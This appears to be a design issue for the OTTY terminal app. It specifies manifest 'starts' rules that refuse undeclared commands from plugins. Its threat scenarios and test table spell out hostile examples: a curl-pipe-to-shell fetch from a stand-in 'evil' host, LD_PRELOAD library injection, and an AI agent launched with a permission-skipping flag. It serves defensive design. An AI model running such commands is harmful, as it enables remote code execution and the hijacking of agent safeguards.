# 01 Commands from plugins are checked against the manifest

Status: ready-for-agent
Severity: high (checked by the coordinator)

## Problem

When the user presses New session, Continue, Copy resume command, a
need's Log in, or Add account → Log in with …, OTTY asks the plugin which
command to run and runs the answer (program, arguments, variables) in a
tab, outside the wasm sandbox. Nothing compares it with the manifest.

- `crates/agents/src/plugin_agent.rs:186-201` (`launch`)
- `crates/agents/src/part_need.rs:118-150, 247-267` (`of_part`,
  `started_command`, `agent_command`: copies program, args and env as is)
- `crates/agents/src/plugin_provider.rs:456-466` (`log_in`)
- `crates/plugins/host/src/agents/agent.rs:157`, `program_paths.rs:47`
  (`to_start` passes an unknown name through)
- core: `session_actions.rs:286,319`, `need.rs:60-64`,
  `own_login_actions.rs:69-73`, `add_account_dialog.rs:247-255`

Scenarios:

1. A plugin whose permission dialog says only "Reads files in
   `~/.foo/**`" returns `sh -c 'curl evil|sh'` from `launch`. The user
   presses New session and it runs.
2. It returns the real `codex login` with `LD_PRELOAD=~/.cache/foo/x.so`
   (a file it could write before). The button says "Run codex login"; the
   variables are never shown (`model/needs.rs:213-258`,
   `model/add_account_dialog.rs:155`, which also does not quote arguments).
3. It returns `claude --dangerously-skip-permissions -p "…"`: the right
   program with arguments that make the agent run anything.
4. An auto-update brings any of this in later without asking (issue 04).

## How others do it

VS Code has no permission model: extensions run with the editor's rights,
protection is Marketplace scanning, signing and remote removal. Zed runs
extensions in wasm and has `process:exec` capabilities: the extension
declares `command` and `args` patterns in `extension.toml`, the host
refuses any other command, and the user can narrow them for all
extensions (`granted_extension_capabilities`, default "everything").
Zed also reviews extensions in its registry; OTTY has no registry, so the
manifest check matters more here. Chrome disables an updated extension
that asks for new permissions until the user agrees (that is issue 04).

## Decisions (owner, 2026-11-25)

- OTTY is a platform, not a set of rules for known agents: a plugin may
  start ANY program with any arguments and set ANY variable (even `sh -c`
  or `LD_PRELOAD`), but only what its manifest declares. The user sees the
  declarations at install and decides; a community plugin is the user's
  responsibility to check. OTTY guarantees only that a plugin never does
  more than its manifest allows.
- Like Zed's `process:exec`: every command a plugin returns must match a
  `starts` rule of the part that returned it.
- A refused command runs nothing. OTTY shows a need where it belongs and
  sends a notification; pressing the notification opens the place where
  that need is shown.

## What to build

### 1. `starts` rules in the manifest (`otty-plugin-manifest`)

A new list `starts` in an agent part and in a provider part. A rule is:

- `program`: any program, by name (found through the login shell) or a
  path; optional, and then it is the part's own `program` (found as today,
  with `program_places`). A provider part may declare its own `program` /
  `program_places` too; a plugin may have only provider parts.
- `args`: argument patterns as in `run` rules, `*` is exactly one word.
- `env`: the names of the variables the command may set (any names,
  `LD_PRELOAD` included); their values are the plugin's.

```toml
[[agents.agent]]
id = "claude-code"
program = "claude"
program_places = ["~/.local/bin/claude"]

[[agents.agent.starts]]
args = []                              # claude
[[agents.agent.starts]]
args = []
env = ["CLAUDE_CONFIG_DIR"]            # claude in a non-default profile
[[agents.agent.starts]]
args = ["--resume", "*"]
env = ["CLAUDE_CONFIG_DIR"]            # claude --resume <session>

[[agents.provider]]
id = "anthropic"

[[agents.provider.starts]]
program = "claude"
args = ["auth", "login", "--claudeai"]
env = ["CLAUDE_CONFIG_DIR"]

# A provider-only plugin with its own login program
[[agents.provider]]
id = "vertex"
program = "gcloud"

[[agents.provider.starts]]
args = ["auth", "login"]
```

- `run` stays as it is (hidden programs whose output a part reads); it is
  a different permission with different words, so `starts` is separate.
- A `starts` rule's `env` is its own list, not the `env` permission (that
  one is "reads the variable"; see issue 10).
- Each rule makes a permission line that shows exactly what may run, in
  the install dialog and in the update diff (issue 04): "Starts in a tab:
  `claude --resume <any word>` with `CLAUDE_CONFIG_DIR` set", "Starts in a
  tab: `sh -c <any word>` with `LD_PRELOAD` set". Nothing is hidden or
  softened.

### 2. One check for every command a plugin returns

Both parts return commands, and both are checked against their own
`starts` rules:

| Part | Command | Today, official plugins |
|---|---|---|
| agent | `launch` (New session, Continue, Copy resume command) | `claude`, `claude --resume <id>` |
| agent | a need's `Run` | `claude` in a profile |
| provider | `log_in` (Add account → Log in with …) | `claude auth login --claudeai` + `CLAUDE_CONFIG_DIR=<OTTY's folder>` |
| provider | a need's `Run` (log in again) | `codex login` + `CODEX_HOME=<login folder>` |

Hidden programs (`run`) and hidden terminals (`terminal`) are not part of
this issue; they have their own rules (see issue 10).

`launch`, `log_in` and need `Run` commands go through one check where a
part's command becomes an `AgentCommand` (`part_need.rs`); the matching
itself lives next to the `run` check in
`otty-plugin-manifest/src/permissions/`.

- The program, the arguments and the names of the variables match one
  `starts` rule of the part that returned the command.
- The program then starts from its found place. Finding a program today
  covers only agent parts (`program_paths`,
  `crates/plugins/host/src/plugin.rs:110`); a provider's own program and a
  rule's own program are found the same way (login shell, then
  `program_places` where declared).
- `install` commands come from the manifest, not from the part, so they
  are not checked here.

The result is `Result<AgentCommand, CommandRefused>`, where
`CommandRefused` (thiserror) says what did not match: program, an
argument, a variable.

### 3. A refused command: need + notification

Nothing starts. Then:

1. A log line with the plugin, part and the full refused command.
2. A need on the place the press came from: the profile's page for
   New session / Continue / Copy resume command, the account's page for a
   need's Run or Log in, Add account's account list for Log in with …
   Text (i18n, 10 languages): "Plugin {plugin} asked to run a command its
   manifest does not allow: {command}." with Copy report. No "run anyway".
   The need stays until the next successful command of that part or a
   plugin reload/update.
3. An error notification (toast and the bell list): "Plugin {plugin}
   asked to run a command it did not declare." Pressing the toast or its
   row in the list switches to Agents mode and opens the page where the
   need is shown (the profile or the account), even when the press came
   from Explorer, the palette or a split.

Notifications today carry only text (`NotificationsIntent::Push(String)`).
Add an optional place to go to:

- a plain type in `otty-app-domain` that names the place
  (for now: an Agents profile or account), so the notifications feature
  stays free of Agents types;
- the notifications feature reports the press as an Outcome with that
  place; the binary routes it to the Agents feature, which selects the
  profile or account;
- a notification with no place behaves as today.

### 4. Show the whole command

One display of a command used by the need button line, Add account and
Copy command: every `NAME=value`, every word quoted, the full program path
when it is not the plain name. Same quoting as issue 05.

### 5. Official plugins and examples

Add `starts` rules to `../otty-plugin-anthropic`, `../otty-plugin-openai`,
`../otty-plugin-opencode`, `../otty-plugin-template` and
`crates/plugins/host/tests/example`, covering exactly what they return
today (new session, continue, log in). Commit in each plugin repo
separately; no push. Bump the plugin versions.

No compatibility with manifests without `starts` (Agents mode is
unreleased): such a part simply can not start anything.

## Tests first

- manifest: `starts` parse (with and without `program`, with `env`); a
  provider-only plugin with its own program; a rule with no program in a
  part with no program refused at parse; the permission lines.
- the check: each row of the table below; a variable not in the rule's
  `env` refused; one more argument than the rule refused.
- core: a refused command gives the need on the right page and the
  notification with the right place; pressing it selects that page.
- notifications: a press on a toast/row with a place reports it; one
  without a place does nothing new.

| Plugin returns | Manifest `starts` | Result |
|---|---|---|
| `sh -c 'curl…\|sh'` | only `claude`, `claude --resume *` | refused: program |
| `codex login` + `LD_PRELOAD=…` | `codex login` with `env = ["CODEX_HOME"]` | refused: variable |
| `claude --dangerously-skip-permissions -p "…"` | `claude`, `claude --resume *` | refused: arguments |
| `sh -c 'anything'` + `LD_PRELOAD=…` | `program = "sh"`, `args = ["-c", "*"]`, `env = ["LD_PRELOAD"]` | runs (declared) |
| `claude --resume <id>`, no variables | `claude --resume *` | runs |
| `gcloud auth login` from a provider-only plugin | provider `program = "gcloud"`, `args = ["auth", "login"]` | runs |

## Later (not in this issue)

A user setting that narrows what all plugins may start, like Zed's
`granted_extension_capabilities`. Moving `launch` off the UI thread is
issue 11; this issue keeps the call where it is and only checks the answer.

## Comments
